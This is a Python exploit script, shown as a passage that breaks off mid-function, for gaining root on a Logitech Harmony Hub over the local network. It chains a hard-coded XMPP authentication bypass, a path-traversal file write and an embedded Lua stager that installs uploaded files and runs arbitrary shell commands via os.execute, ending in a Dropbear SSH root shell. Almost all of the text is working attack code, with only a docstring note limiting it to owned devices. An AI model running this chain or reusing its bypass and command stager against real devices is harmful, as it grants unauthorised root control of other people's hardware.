#!/usr/bin/env python3
"""Root an owned Harmony Hub over LAN using the original XMPP local API path.

Flow:
  1. Prompt for the hub IP address when --host is not supplied.
  2. Authenticate to the hub's local XMPP service with the known local bypass.
  3. Write /etc/tdeenable through harmony.log?put path traversal.
  4. Use TDE-unlocked jsonfiletransfer to stage a Lua installer package.
  5. Trigger the installer, write MIPS Dropbear, start SSH, and open root shell.

Only Python standard library calls are used. Keep this for owned devices only.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import html
import http.client
import json
import os
import pathlib
import re
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from dataclasses import dataclass
from typing import Any
from xml.sax.saxutils import escape


SCRIPT_DIR = pathlib.Path(__file__).resolve().parent
try:
    import dropbear_source
except ImportError:  # a source checkout: the module is beside tools/hub-root
    sys.path.insert(0, str(SCRIPT_DIR.parent.parent))
    import dropbear_source
DEFAULT_XMPP_PORT = 5222
DEFAULT_HBUS_PORT = 8088
DEFAULT_SSH_PORT = 22
DEFAULT_DOMAIN = "svcs.myharmony.com"
DEFAULT_CHUNK_SIZE = 1400
XMPP_AUTOMATION_CONFIG_URI = "dynamite://HomeAutomationService/Config/"
LUA_CHUNK_SIZE = 512
ELF_MACHINES = {8: "MIPS", 40: "ARM"}

STAGER_LUA = r'''
module(..., package.seeall)

local json = require("json")
local nativeBase64Ok, nativeBase64 = pcall(require, "base64")
local STAGE = __STAGE_JSON__
local RESULT = STAGE .. "/result.json"
local moduleObj

local function new(self)
  local obj = {}
  setmetatable(obj, self)
  self.__index = self
  return obj
end

function instance(self)
  if not moduleObj then
    moduleObj = new(self)
  end
  return moduleObj
end

local function shellQuote(s)
  return "'" .. string.gsub(s, "'", "'\\''") .. "'"
end

local function dirname(path)
  return string.match(path, "^(.*)/[^/]+$") or "/"
end

local function mkdirp(path)
  os.execute("mkdir -p " .. shellQuote(path))
end

local function readAll(path)
  local f, err = io.open(path, "rb")
  if not f then error("read failed " .. path .. ": " .. tostring(err)) end
  local data = f:read("*a") or ""
  f:close()
  return data
end

local function writeAll(path, data)
  mkdirp(dirname(path))
  local f, err = io.open(path, "wb")
  if not f then error("write failed " .. path .. ": " .. tostring(err)) end
  local ok, werr = f:write(data or "")
  local cok, cerr = f:close()
  if not ok or not cok then error("write failed " .. path .. ": " .. tostring(werr or cerr)) end
end

-- Install files without rewriting the ones already there, all or nothing.
-- A file with the same bytes is left alone (and any hard link to it:
-- Melodious links its Dropbear to /data/rootssh/bin/dropbearmulti). Every
-- other file is first written beside its destination as <path>.rootssh-new
-- with its mode; only when all of them are written are they renamed into
-- place. So a write that fails (a full flash) changes nothing, the new
-- files never appear one by one (a wrapper without the binary it runs),
-- none is ever in place without its execute bits, and a running program
-- keeps its own copy. Truncating in place would rewrite that program under
-- it: on the hub's unionfs, a running binary reached by another hard-linked
-- path is not write-protected.
local function sameBytes(path, data)
  local f = io.open(path, "rb")
  if not f then return false end
  local same = f:seek("end") == #data
  if same then
    f:seek("set", 0)
    local pos = 1
    while same and pos <= #data do
      local block = f:read(65536)
      same = block ~= nil and block == string.sub(data, pos, pos + #block - 1)
      pos = pos + (block and #block or 0)
    end
  end
  f:close()
  return same
end

local function stageFile(path, data, mode)
  local tmp = path .. ".rootssh-new"
  os.remove(tmp)
  local ok, err = pcall(writeAll, tmp, data)
  if ok and mode then
    local rc = os.execute("chmod " .. mode .. " " .. shellQuote(tmp))
    if rc ~= 0 and rc ~= true then
      ok, err = false, "chmod failed " .. tmp
    end
  end
  if not ok then
    os.remove(tmp)
    error(err, 0)
  end
  return tmp
end

-- files: a list of {path=, data= or load=function() return data end, mode=}.
-- Returns how many were replaced.
local function replaceFiles(files)
  local staged = {}
  local ok, err = pcall(function()
    for _, file in ipairs(files) do
      local data = file.data or file.load()
      if not sameBytes(file.path, data) then
        table.insert(staged, {tmp = stageFile(file.path, data, file.mode), path = file.path})
      end
    end
  end)
  if not ok then
    for _, s in ipairs(staged) do os.remove(s.tmp) end
    error(err, 0)
  end
  for i, s in ipairs(staged) do
    local rok, rerr = os.rename(s.tmp, s.path)
    if not rok then
      for j = i, #staged do os.remove(staged[j].tmp) end
      error("rename failed " .. s.path .. ": " .. tostring(rerr))
    end
  end
  return #staged
end

local function b64decode(data)
  local alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
  data = string.gsub(data or "", "[^" .. alphabet .. "=]", "")
  if nativeBase64Ok and nativeBase64 and nativeBase64.decode then
    return nativeBase64.decode(data)
  end
  return (data:gsub(".", function(ch)
    if ch == "=" then return "" end
    local value = string.find(alphabet, ch, 1, true)
    if not value then return "" end
    value = value - 1
    local bits = ""
    for i = 6, 1, -1 do
      if value % (2 ^ i) - value % (2 ^ (i - 1)) > 0 then
        bits = bits .. "1"
      else
        bits = bits .. "0"
      end
    end
    return bits
  end):gsub("%d%d%d?%d?%d?%d?%d?%d?", function(bits)
    if #bits ~= 8 then return "" end
    local value = 0
    for i = 1, 8 do
      if string.sub(bits, i, i) == "1" then
        value = value + 2 ^ (8 - i)
      end
    end
    return string.char(value)
  end))
end

local function saveResult(ok, extra)
  local body = extra or {}
  body.ok = ok and true or false
  body.updatedAt = os.time()
  writeAll(RESULT, json.encode(body))
end

local function install()
  local manifest = json.decode(readAll(STAGE .. "/manifest.json"))
  local installed = {}
  local files = {}

  for _, file in ipairs(manifest.files or {}) do
    local mode = file.mode and string.match(file.mode, "^[0-7][0-7][0-7]$")
    table.insert(files, {path = file.path, mode = mode, load = function()
      local parts = {}
      for i = 1, tonumber(file.chunks or 0) do
        table.insert(parts, readAll(STAGE .. "/chunks/" .. file.id .. "." .. tostring(i)))
      end
      local data = b64decode(table.concat(parts, ""))
      if tonumber(file.bytes or 0) ~= #data then
        error("size mismatch for " .. file.path .. ": got " .. tostring(#data))
      end
      return data
    end})
    table.insert(installed, file.path)
  end
  replaceFiles(files)
  for _, file in ipairs(files) do
    if file.mode then
      os.execute("chmod " .. file.mode .. " " .. shellQuote(file.path))
    end
  end

  for _, command in ipairs(manifest.commands or {}) do
    os.execute(command)
  end

  saveResult(true, {installed = installed})
end

function discover(self)
  local ok, err = pcall(install)
  if not ok then
    -- Recorded if it can be (on a full flash this write can fail too).
    pcall(saveResult, false, {error = tostring(err)})
    return {}
  end
  return {["rootssh"] = {id = "rootssh", type = "rootssh", name = "Root SSH"}}
end
'''


@dataclass
class XmppResponse:
    raw: str
    code: str
    error: str
    payload: str


def _overlapped_pair(
    first: Any,
    second: Any,
) -> tuple[Any, Any]:
    """Run `first` in a worker thread and `second` on this thread, concurrently.

    The hub's engine answers a second command while a first one is still
    blocked (a wedged update check keeps answering setup.firmware?status), so
    two commands sent back to back are both in flight there. Used to make a
    status-4 settle check enter while a trigger check still holds status 5.
    """
    box: dict[str, Any] = {}

    def run_first() -> None:
        try:
            box["first"] = first()
        except BaseException as exc:  # noqa: BLE001 - reported to the caller below
            box["first_error"] = exc

    worker = threading.Thread(target=run_first, name="harmony-overlap", daemon=True)
    worker.start()
    second_error: BaseException | None = None
    second_value: Any = None
    try:
        second_value = second()
    except BaseException as exc:  # noqa: BLE001
        second_error = exc
    worker.join(timeout=1.0)
    if second_error is not None:
        raise second_error
    if "first_error" in box:
        raise box["first_error"]
    if "first" not in box:
        # The first call is still running on the hub; that is the point of the
        # overlap, so an unanswered first command is not an error here.
        return None, second_value
    return box["first"], second_value


class HttpPostTransport:
    """Plain JSON hbus, usable without a hub ID when the hub is unprovisioned.

    Mode 3 permits only getProvisionInfo. Never fall back to another transport.
    """

    def __init__(self, host: str, port: int = DEFAULT_HBUS_PORT) -> None:
        self.url = f"http://{host}:{port}/"
        # Do not use environment proxies, redirect requests, or replay writes.

    def call(self, cmd: str, params: Any, timeout: int = 20) -> dict[str, Any]:
        call_id = os.urandom(8).hex()
        body = json.dumps({"id": call_id, "cmd": cmd, "params": params, "timeout": timeout}, separators=(",", ":")).encode("utf-8")
        url = urllib.parse.urlsplit(self.url)
        conn = http.client.HTTPConnection(url.hostname, url.port, timeout=timeout + 8)
        try:
            conn.request("POST", "/", body, {"Content-Type": "application/json", "Origin": "http://sl.dhg.myharmony.com"})
            response = conn.getresponse()
            raw = response.read(2_000_001)
            if len(raw) > 2_000_000:
                raise RuntimeError("HTTP hbus response exceeds 2 MB")
            if response.status != 200:
                raise RuntimeError(f"HTTP hbus status {response.status}: {raw[:500]!r}")
            result = json.loads(raw)
            if not isinstance(result, dict) or str(result.get("id")) != call_id or "code" not in result:
                raise RuntimeError("HTTP hbus response has no matching ID/code")
            return result
        finally:
            conn.close()

    def call_pair(
        self,
        cmd_a: str,
        params_a: Any,
        cmd_b: str,
        params_b: Any,
        timeout_a: int = 20,
        timeout_b: int = 20,
    ) -> tuple[dict[str, Any], dict[str, Any]]:
        """Send two commands so the hub has both in flight at the same time.

        Each 8088 POST is its own connection, so the two calls only have to
        overlap on the hub. The first is started in a worker thread and is not
        waited for before the second is sent.
        """
        return _overlapped_pair(
            lambda: self.call(cmd_a, params_a, timeout_a),
            lambda: self.call(cmd_b, params_b, timeout_b),
        )


class JsonRootTransport:
    """Adapt the existing root flow to structured JSON, with no XMPP/WS fallback."""

    def __init__(self, transport: Any) -> None:
        self.transport = transport

    def __enter__(self) -> "JsonRootTransport":
        begin = getattr(self.transport, "begin_session", None)
        if callable(begin):
            begin()
        return self

    def __exit__(self, *args: Any) -> None:
        close = getattr(self.transport, "close_session", None)
        if callable(close):
            close()

    def call(self, cmd: str, body: Any = "", timeout: int = 20) -> XmppResponse:
        if isinstance(body, str):
            head, separator, content = body.partition("&content=")
            params = dict(part.split("=", 1) for part in head.split("&") if "=" in part)
            if separator:
                params["content"] = json.loads(content)
        else:
            params = body
        return self._to_response(self.transport.call(cmd, params, timeout))

    def call_pair(
        self,
        cmd_a: str,
        params_a: Any,
        cmd_b: str,
        params_b: Any,
        timeout_a: int = 20,
        timeout_b: int = 20,
    ) -> tuple[XmppResponse | None, XmppResponse]:
        """Send two commands so both are in flight on the hub at the same time."""
        pair = getattr(self.transport, "call_pair", None)
        if not callable(pair):
            raise NotImplementedError("the selected transport cannot overlap two commands")
        first, second = pair(cmd_a, params_a, cmd_b, params_b, timeout_a, timeout_b)
        return (
            None if first is None else self._to_response(first),
            self._to_response(second),
        )

    def _to_response(self, result: Any) -> XmppResponse:
        data = result.get("data") if isinstance(result, dict) else None
        # LTCP's envelope code is 200 even when the engine rejects the verb.
        code = str(data.get("errorCode", result.get("code", ""))) if isinstance(data, dict) else str(result.get("code", ""))
        error = str(data.get("errorString", "")) if isinstance(data, dict) else str(result.get("msg", ""))
        payload = data if isinstance(data, str) else json.dumps(data, separators=(",", ":"))
        return XmppResponse(json.dumps(result), code, error, payload)


def recv_until(sock: socket.socket, needles: list[bytes], timeout: float = 10.0, limit: int = 2_000_000) -> str:
    end = time.time() + timeout
    chunks: list[bytes] = []
    data = b""
    while time.time() < end and len(data) < limit:
        try:
            chunk = sock.recv(16384)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        data = b"".join(chunks)
        if any(needle in data for needle in needles):
            break
    return data.decode("utf-8", "replace")


def extract_attr(text: str, name: str) -> str:
    match = re.search(rf"{re.escape(name)}=['\"]([^'\"]*)['\"]", text)
    return html.unescape(match.group(1)) if match else ""


def extract_payload(text: str) -> str:
    cdata = re.search(r"<!\[CDATA\[(.*?)\]\]>", text, re.S)
    if cdata:
        return cdata.group(1)
    oa = re.search(r"<oa\b[^>]*>(.*?)</oa>", text, re.S)
    if oa:
        return html.unescape(oa.group(1))
    return ""


class XmppTransport:
    def __init__(self, host: str, port: int) -> None:
        self.host = host
        self.port = port
        self.sock: socket.socket | None = None
        self.counter = 0
        self._incoming = b""

    def __enter__(self) -> "XmppTransport":
        self.open()
        return self

    def __exit__(self, exc_type: object, exc: object, tb: object) -> None:
        self.close()

    def open(self) -> None:
        stream = (
            "<stream:stream to='connect.logitech.com' xmlns='jabber:client' "
            "xmlns:stream='http://etherx.jabber.org/streams' version='1.0'>"
        )
        token = base64.b64encode(b"\x00harmony-root-tool\x00x").decode("ascii")
        sock = socket.create_connection((self.host, self.port), timeout=8)
        try:
            sock.settimeout(2)
            sock.sendall(stream.encode("utf-8"))
            features = recv_until(sock, [b"</stream:features>"], 4)
            auth = (
                "<auth xmlns='urn:ietf:params:xml:ns:xmpp-sasl' "
                f"mechanism='PLAIN'>{token}</auth>"
            )
            sock.sendall(auth.encode("utf-8"))
            auth_response = recv_until(sock, [b"success", b"failure"], 5)
            if not auth_response and not features:
                raise TimeoutError("XMPP handshake timed out without response")
            if "<success" not in auth_response:
                raise RuntimeError("XMPP auth failed: " + auth_response[:500])
            sock.sendall(stream.encode("utf-8"))
            recv_until(sock, [b"</stream:features>"], 4)
        except BaseException:
            sock.close()
            raise
        self.sock = sock
        self._incoming = b""

    def close(self) -> None:
        if self.sock:
            try:
                self.sock.close()
            finally:
                self.sock = None

    def call(self, cmd: str, params: Any, timeout: int = 20) -> XmppResponse:
        return self.await_iq(self.send_iq(cmd, params), timeout)

    def send_iq(self, cmd: str, body: object | str = "") -> str:
        """Write one IQ and return its id without waiting for the reply.

        The hub keeps running the command; its stanza is dropped by
        receive_iq when it arrives later, so the session stays usable.
        """
        if not self.sock:
            raise RuntimeError("XMPP session is not open")
        self.counter += 1
        cmd_id = f"xr-{self.counter}-{int(time.time() * 1000)}"
        if isinstance(body, str):
            encoded = body
        else:
            encoded = json.dumps(body, separators=(",", ":"))
        stanza = (
            f"<iq type='get' id='{cmd_id}' from='harmony-root-tool'>"
            f"<oa xmlns='connect.logitech.com' mime='{escape(cmd)}'>{escape(encoded)}</oa>"
            "</iq>"
        )
        self.sock.sendall(stanza.encode("utf-8"))
        return cmd_id

    def await_iq(self, cmd_id: str, timeout: float) -> XmppResponse:
        raw = self.receive_iq(cmd_id, timeout)
        return XmppResponse(
            raw=raw,
            code=extract_attr(raw, "errorcode"),
            error=extract_attr(raw, "errorstring"),
            payload=extract_payload(raw),
        )

    def call_pair(
        self,
        cmd_a: str,
        params_a: Any,
        cmd_b: str,
        params_b: Any,
        timeout_a: int = 20,
        timeout_b: int = 20,
    ) -> tuple[XmppResponse | None, XmppResponse]:
        """Put two commands in flight on the hub at the same time.

        The first is written and deliberately not awaited before the second is
        written, so the hub dispatches the second while the first still runs.
        The first reply is drained afterwards when it has already arrived.
        """
        first_id = self.send_iq(cmd_a, params_a)
        second = self.await_iq(self.send_iq(cmd_b, params_b), timeout_b)
        first: XmppResponse | None = None
        try:
            first = self.await_iq(first_id, min(timeout_a, 5))
        except Exception as exc:  # noqa: BLE001 - the first call may still be running
            print(f"first command of the pair did not answer in time: {exc}")
        return first, second

    def receive_iq(self, cmd_id: str, timeout: float) -> str:
        """Wait for the complete matching stanza, retaining fragmented TCP data."""
        assert self.sock is not None
        deadline = time.monotonic() + timeout
        while True:
            match = re.search(rb"<iq\b[^>]*?(?:/>|>.*?</iq\s*>)", self._incoming, re.S)
            if match:
                raw = match.group().decode("utf-8")
                self._incoming = self._incoming[match.end():]
                stanza = ET.fromstring(raw)
                if stanza.get("id") == cmd_id:
                    return raw
                continue
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise TimeoutError(f"Timed out waiting for complete XMPP reply {cmd_id}")
            self.sock.settimeout(min(remaining, 2))
            try:
                chunk = self.sock.recv(65536)
            except socket.timeout:
                continue
            if not chunk:
                raise ConnectionError(f"XMPP disconnected before completing reply {cmd_id}")
            self._incoming += chunk
            if len(self._incoming) > 2_000_000:
                raise RuntimeError("XMPP reply exceeds the 2 MB receive limit")


class WebSocketTransport:
    def __init__(self, host: str, hub_id: str, port: int, domain: str) -> None:
        self.host = host
        self.hub_id = hub_id
        self.port = port
        self.domain = domain

    @staticmethod
    def _frame(payload: bytes, opcode: int = 1) -> bytes:
        mask = os.urandom(4)
        length = len(payload)
        if length < 126:
            header = struct.pack("!BB", 0x80 | opcode, 0x80 | length)
        elif length < 65536:
            header = struct.pack("!BBH", 0x80 | opcode, 0x80 | 126, length)
        else:
            header = struct.pack("!BBQ", 0x80 | opcode, 0x80 | 127, length)
        return header + mask + bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))

    @staticmethod
    def _recv_exact(sock: socket.socket, size: int, pending: bytearray | None = None) -> bytes:
        out = b""
        if pending:
            out = bytes(pending[:size])
            del pending[:size]
        while len(out) < size:
            chunk = sock.recv(size - len(out))
            if not chunk:
                raise ConnectionError("WebSocket disconnected before completing a frame")
            out += chunk
        return out

    def _recv_ws(self, sock: socket.socket, timeout: float, pending: bytearray | None = None) -> str:
        deadline = time.monotonic() + timeout
        message = bytearray()
        started = False
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise TimeoutError("Timed out waiting for WebSocket message")
            sock.settimeout(remaining)
            first, second = self._recv_exact(sock, 2, pending)
            opcode, final = first & 0x0F, bool(first & 0x80)
            if first & 0x70:
                raise RuntimeError("Unsupported WebSocket extensions")
            length = second & 0x7F
            if length == 126:
                length = struct.unpack("!H", self._recv_exact(sock, 2, pending))[0]
            elif length == 127:
                length = struct.unpack("!Q", self._recv_exact(sock, 8, pending))[0]
            if length > 2_000_000 or len(message) + length > 2_000_000:
                raise RuntimeError("WebSocket reply exceeds the 2 MB receive limit")
            if opcode >= 8 and (not final or length > 125):
                raise RuntimeError("Invalid WebSocket control frame")
            mask = self._recv_exact(sock, 4, pending) if second & 0x80 else b""
            payload = self._recv_exact(sock, length, pending)
            if mask:
                payload = bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))
            if opcode == 8:
                raise ConnectionError("Hub closed the WebSocket before replying")
            if opcode == 9:
                sock.sendall(self._frame(payload, opcode=10))
                continue
            if opcode == 10:
                continue
            if opcode == 1 and not started:
                started = True
            elif opcode != 0 or not started:
                raise RuntimeError("Unexpected WebSocket data frame")
            message.extend(payload)
            if final:
                return message.decode("utf-8")

    def call(self, cmd: str, params: Any, timeout: int = 20) -> dict[str, Any]:
        call_id = f"xroot-{int(time.time() * 1000)}"
        body = {"hubId": self.hub_id, "timeout": timeout, "hbus": {"id": call_id, "cmd": cmd, "params": params}}
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        request = (
            f"GET /?domain={self.domain}&hubId={self.hub_id} HTTP/1.1\r\n"
            f"Host: {self.host}:{self.port}\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n"
        )
        with socket.create_connection((self.host, self.port), timeout=8) as sock:
            sock.sendall(request.encode("ascii"))
            received = bytearray()
            while b"\r\n\r\n" not in received:
                part = sock.recv(4096)
                if not part:
                    raise ConnectionError("Hub disconnected during WebSocket upgrade")
                received.extend(part)
                if len(received) > 65536:
                    raise RuntimeError("WebSocket upgrade headers exceed 64 KB")
            header_bytes, remainder = bytes(received).split(b"\r\n\r\n", 1)
            headers = header_bytes.decode("iso-8859-1")
            if headers.splitlines()[0].split()[1:2] != ["101"]:
                raise RuntimeError("websocket upgrade failed: " + headers[:500])
            fields = dict(line.lower().split(":", 1) for line in headers.splitlines()[1:] if ":" in line)
            expected = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode("ascii")).digest()).decode("ascii")
            # Header names are case-insensitive; the accept value is not.
            accept = next((line.split(":", 1)[1].strip() for line in headers.splitlines()[1:] if line.lower().startswith("sec-websocket-accept:")), "")
            if fields.get("upgrade", "").strip() != "websocket" or accept != expected:
                raise RuntimeError("Invalid WebSocket upgrade response")
            sock.sendall(self._frame(json.dumps(body, separators=(",", ":")).encode("utf-8")))
            pending = bytearray(remainder)
            deadline = time.monotonic() + timeout + 8
            while True:
                reply = json.loads(self._recv_ws(sock, deadline - time.monotonic(), pending))
                hbus = reply.get("hbus", reply) if isinstance(reply, dict) else {}
                if isinstance(hbus, dict) and hbus.get("id", call_id) == call_id and response_code(reply):
                    return reply

    def call_pair(
        self,
        cmd_a: str,
        params_a: Any,
        cmd_b: str,
        params_b: Any,
        timeout_a: int = 20,
        timeout_b: int = 20,
    ) -> tuple[dict[str, Any] | None, dict[str, Any]]:
        """Send two commands so the hub has both in flight at the same time.

        Every call here is its own WebSocket connection, so the two only have
        to overlap on the hub; the first runs in a worker thread.
        """
        return _overlapped_pair(
            lambda: self.call(cmd_a, params_a, timeout_a),
            lambda: self.call(cmd_b, params_b, timeout_b),
        )


def response_code(obj: Any) -> str:
    if isinstance(obj, dict):
        if "code" in obj:
            return str(obj["code"])
        for value in obj.values():
            code = response_code(value)
            if code:
                return code
    if isinstance(obj, list):
        for value in obj:
            code = response_code(value)
            if code:
                return code
    return ""


def response_preview(obj: Any, limit: int = 500) -> str:
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=True)[:limit]


def response_data(obj: Any) -> Any:
    if isinstance(obj, dict):
        if "data" in obj and any(key in obj for key in ("code", "errorcode", "errorCode", "cmd", "command")):
            return obj["data"]
        for value in obj.values():
            found = response_data(value)
            if found is not None:
                return found
    if isinstance(obj, list):
        for value in obj:
            found = response_data(value)
            if found is not None:
                return found
    return None


def parse_json_if_string(value: Any) -> Any:
    if not isinstance(value, str):
        return value
    try:
        return json.loads(value)
    except json.JSONDecodeError:
        return value


def _add_unique_numeric_id(out: list[str], value: object) -> None:
    text = str(value or "").strip()
    if re.fullmatch(r"\d{4,}", text) and text not in out:
        out.append(text)


def extract_numeric_ids(text: str) -> list[str]:
    """Extract likely Harmony Hub/GlobalRemote IDs from LAN/XMPP/USB-ish text."""
    ids: list[str] = []

    # Preference files often contain cloudAuth as:
    #   svcs.myharmony.com;<accountId>;<globalRemoteId>;<token>
    # The 8088 WebSocket hubId is the GlobalRemote/active remote ID, so prefer
    # field 3 and keep field 2 as a lower-priority fallback candidate.
    for match in re.finditer(r'"?cloudAuth"?\s*[,=:]\s*"?([^"\n\r]+)', text, re.I):
        parts = [part.strip().strip('"') for part in match.group(1).split(';')]
        if len(parts) >= 3:
            _add_unique_numeric_id(ids, parts[2])
        if len(parts) >= 2:
            _add_unique_numeric_id(ids, parts[1])

    key_names = (
        "activeRemoteId", "activeRemoteID", "active_remote_id",
        "remoteId", "remoteID", "remote_id",
        "hubId", "hubID", "hub_id",
        "globalRemoteId", "globalRemoteID", "GlobalRemoteId", "global_remote_id",
        "globalRemote", "GlobalRemote",
    )
    key_alt = "|".join(re.escape(name) for name in key_names)
    for pattern in [
        rf'"(?:{key_alt})"\s*:\s*"?(\d{{4,}})"?',
        rf'\b(?:{key_alt})\s*[,=:]\s*"?(\d{{4,}})"?',
        r'req:[^:\s]+:(\d{4,})',
        r'(\d{6,})Harmony\+Hub',
    ]:
        for match in re.finditer(pattern, text, re.I):
            _add_unique_numeric_id(ids, match.group(1))
    return ids


def delete_saved_hub_ids(host: str) -> list[str]:
    """Delete/scrub cached Hub ID handoff files.

    Factory reset can leave a new/empty provisioning state behind while these
    files still contain a Hub ID from an older pairing or another hub.  The
    WebSocket 8088 layer rejects those with HTTP 401 "Wrong hubId".
    """
    removed: list[str] = []
    config_dir = pathlib.Path.home() / ".harmony-hub"
    for path in [config_dir / "hub_id.txt", config_dir / "last_root.json", SCRIPT_DIR / "harmony_hub_id.txt", SCRIPT_DIR / "harmony_hub_id.json"]:
        try:
            if path.exists():
                path.unlink()
                removed.append(str(path))
        except OSError as exc:
            print(f"WARNING: could not remove stale Hub ID file {path}: {exc}")
    known_path = config_dir / "known_hubs.json"
    try:
        if known_path.exists():
            known = json.loads(known_path.read_text(encoding="utf-8"))
            if isinstance(known, dict):
                if host in known:
                    del known[host]
                    known_path.write_text(json.dumps(known, indent=2, sort_keys=True) + "\n", encoding="utf-8")
                    removed.append(str(known_path) + f"[{host}]")
                elif not known:
                    known_path.unlink()
                    removed.append(str(known_path))
    except (OSError, json.JSONDecodeError) as exc:
        print(f"WARNING: could not scrub known_hubs.json: {exc}")
    return removed


def load_saved_hub_ids(host: str, include_global: bool = False) -> list[str]:
    """Load cached Hub IDs, preferring only host-scoped records by default.

    Old versions also loaded global text/json handoff files unconditionally.
    After factory reset or when moving between hubs, that can feed a stale ID
    into the 8088 WebSocket preflight and produce HTTP 401 "Wrong hubId".
    """
    ids: list[str] = []

    def add(value: object) -> None:
        if value is None:
            return
        text = str(value).strip()
        if re.fullmatch(r"\d{4,}", text) and text not in ids:
            ids.append(text)

    def json_host_matches(data: object) -> bool:
        return isinstance(data, dict) and str(data.get("host") or "").strip() == host

    config_dir = pathlib.Path.home() / ".harmony-hub"

    # Host-scoped cache is the safest saved source.  It can still be stale after
    # factory reset, so --ignore-saved-hub-id remains the best reset path.
    known_path = config_dir / "known_hubs.json"
    try:
        if known_path.exists():
            known = json.loads(known_path.read_text(encoding="utf-8"))
            if isinstance(known, dict):
                host_data = known.get(host)
                if isinstance(host_data, dict):
                    add(host_data.get("hub_id"))
    except (OSError, json.JSONDecodeError):
        pass

    for path in [config_dir / "last_root.json", SCRIPT_DIR / "harmony_hub_id.json"]:
        try:
            if not path.exists():
                continue
            data = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            continue
        if json_host_matches(data) or include_global:
            add(data.get("hub_id") if isinstance(data, dict) else None)

    if include_global:
        for path in [config_dir / "hub_id.txt", SCRIPT_DIR / "harmony_hub_id.txt"]:
            try:
                if path.exists():
                    add(path.read_text(encoding="utf-8").strip())
            except OSError:
                pass
    return ids

def discover_hub_ids_http(host: str, port: int) -> list[str]:
    probes = [
        {"id": 1, "cmd": "setup.account?getProvisionInfo", "timeout": 10000},
        {"id": 2, "cmd": "vnd.logitech.setup/vnd.logitech.account?getProvisionInfo", "timeout": 10000},
        {"id": 3, "cmd": "connect.sysinfo?get", "timeout": 10000},
        {"id": 4, "cmd": "setup.account?getGlobalRemote", "timeout": 10000},
        {"id": 5, "cmd": "vnd.logitech.setup/vnd.logitech.account?getGlobalRemote", "timeout": 10000},
        {"id": 6, "cmd": "setup.device?getDeviceInfo", "timeout": 10000},
        {"id": 7, "cmd": "vnd.logitech.setup/vnd.logitech.device?getDeviceInfo", "timeout": 10000},
    ]
    ids: list[str] = []
    for body in probes:
        request = urllib.request.Request(
            f"http://{host}:{port}/",
            data=json.dumps(body, separators=(",", ":")).encode("utf-8"),
            method="POST",
            headers={
                "Origin": "http://sl.dhg.myharmony.com",
                "Content-Type": "application/json",
                "Accept": "application/json",
            },
        )
        try:
            with urllib.request.urlopen(request, timeout=8) as response:
                text = response.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            text = exc.read().decode("utf-8", "replace")
        except Exception:
            continue
        for value in extract_numeric_ids(text):
            if value not in ids:
                ids.append(value)
    return ids


def is_port_open(host: str, port: int, timeout: float = 3.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def automation_resource_from_response(response: dict[str, Any]) -> tuple[dict[str, Any] | None, dict[str, Any]]:
    data = parse_json_if_string(response_data(response))
    if not isinstance(data, dict):
        return None, {}
    resource = parse_json_if_string(data.get("resource"))
    if not isinstance(resource, dict):
        return None, data
    return resource, data


def automation_put_params(resource: dict[str, Any], data: dict[str, Any]) -> dict[str, Any]:
    params: dict[str, Any] = {"uri": XMPP_AUTOMATION_CONFIG_URI, "resource": resource}
    if data.get("hetag") is not None:
        params["hetag"] = data.get("hetag")
    elif data.get("heTag") is not None:
        params["hetag"] = data.get("heTag")
    return params


def enable_xmpp_with_websocket(
    host: str,
    hbus_port: int,
    domain: str,
    hub_ids: list[str],
    xmpp_port: int,
    wait_s: int,
) -> bool:
    if is_port_open(host, xmpp_port):
        print(f"xmpp_port_{xmpp_port}_open=true")
        return True
    if not hub_ids:
        print("xmpp_enable_candidates=none")
        print("Could not infer a hub ID for the 8088 WebSocket preflight. Re-run with --hub-id <id>.")
        return False

    print("xmpp_port_open_before_enable=false")
    print("xmpp_enable_candidates=" + ",".join(hub_ids))
    wrong_hub_ids: list[str] = []
    for hub_id in hub_ids:
        print(f"Trying to enable XMPP through WebSocket hub id {hub_id}...")
        try:
            ws = WebSocketTransport(host, hub_id, hbus_port, domain)
            get_resp = ws.call("proxy.resource?get", {"uri": XMPP_AUTOMATION_CONFIG_URI}, 30)
        except Exception as exc:  # noqa: BLE001
            msg = str(exc)
            print(f"proxy.resource?get failed for hub id {hub_id}: {msg}")
            if "Wrong hubId" in msg or "401" in msg:
                wrong_hub_ids.append(hub_id)
            continue

        get_code = response_code(get_resp)
        print(f"proxy.resource?get code={get_code or '?'} preview={response_preview(get_resp)}")
        if get_code and get_code != "200":
            continue

        resource, data = automation_resource_from_response(get_resp)
        if resource is None:
            print("Automation config response did not include a parseable resource; trying next hub id.")
            continue

        old_value = resource.get("enableXMPP")
        resource["enableXMPP"] = 1
        params = automation_put_params(resource, data)

        try:
            put_resp = ws.call("proxy.resource?put", params, 45)
        except Exception as exc:  # noqa: BLE001
            print(f"proxy.resource?put failed for hub id {hub_id}: {exc}")
            continue
        put_code = response_code(put_resp)
        print(
            "proxy.resource?put enableXMPP "
            f"{old_value!r}->1 code={put_code or '?'} preview={response_preview(put_resp)}"
        )
        if put_code == "412":
            latest_resource, latest_data = automation_resource_from_response(put_resp)
            if latest_resource is None:
                continue
            conflict_value = latest_resource.get("enableXMPP")
            latest_resource["enableXMPP"] = 1
            try:
                put_resp = ws.call("proxy.resource?put", automation_put_params(latest_resource, latest_data), 45)
            except Exception as exc:  # noqa: BLE001
                print(f"proxy.resource?put conflict retry failed for hub id {hub_id}: {exc}")
                continue
            put_code = response_code(put_resp)
            print(
                "proxy.resource?put conflict retry enableXMPP "
